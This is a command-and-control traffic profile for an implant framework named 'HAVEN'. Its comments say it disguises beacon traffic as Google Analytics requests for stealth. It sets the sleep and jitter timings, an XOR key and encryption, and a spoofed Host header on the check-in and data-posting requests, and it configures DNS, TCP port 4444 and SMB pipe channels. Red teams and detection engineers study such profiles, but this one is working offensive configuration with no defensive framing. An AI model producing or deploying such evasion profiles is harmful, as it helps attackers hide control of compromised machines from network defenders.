# HAVEN C2 — Google Profile
# Mimics Google Analytics traffic for stealth

set user_agent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36";
set sleep 90;
set jitter 15;
set encryption "chacha";
set xor_key 0xCC;
set base64_url_safe true;
set http_get_uri "/analytics/";
set http_post_uri "/collect/";
set metadata_prepend "G";
set metadata_append "L";

http-get {
    header "Host" "www.google-analytics.com";
    header "Accept" "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8";
    header "Accept-Encoding" "gzip, deflate, br";
    header "Connection" "keep-alive";
    parameter "v" "1";
    parameter "tid" "UA-XXXXXXXX-X";
    parameter "cid" "XXXXXX.XXXXXX";
    parameter "t" "pageview";
    parameter "dp" "/beacon/";
    parameter "dt" "HAVEN";
}

http-post {
    header "Host" "www.google-analytics.com";
    header "Content-Type" "application/x-www-form-urlencoded";
    header "Accept" "*/*";
    header "Accept-Encoding" "gzip, deflate, br";
    header "Connection" "keep-alive";
    parameter "v" "1";
    parameter "tid" "UA-XXXXXXXX-X";
    parameter "cid" "XXXXXX.XXXXXX";
    parameter "t" "event";
    parameter "ec" "beacon";
    parameter "ea" "checkin";
}

metadata {
    prepend "G";
    append "L";
    xor 0xCC;
    base64 true;
    mask 0;
}

dns {
    domain "google.com";
    subdomain "analytics";
    record_types ["TXT", "A"];
}

tcp {
    port 4444;
}

smb {
    pipe "google";
}
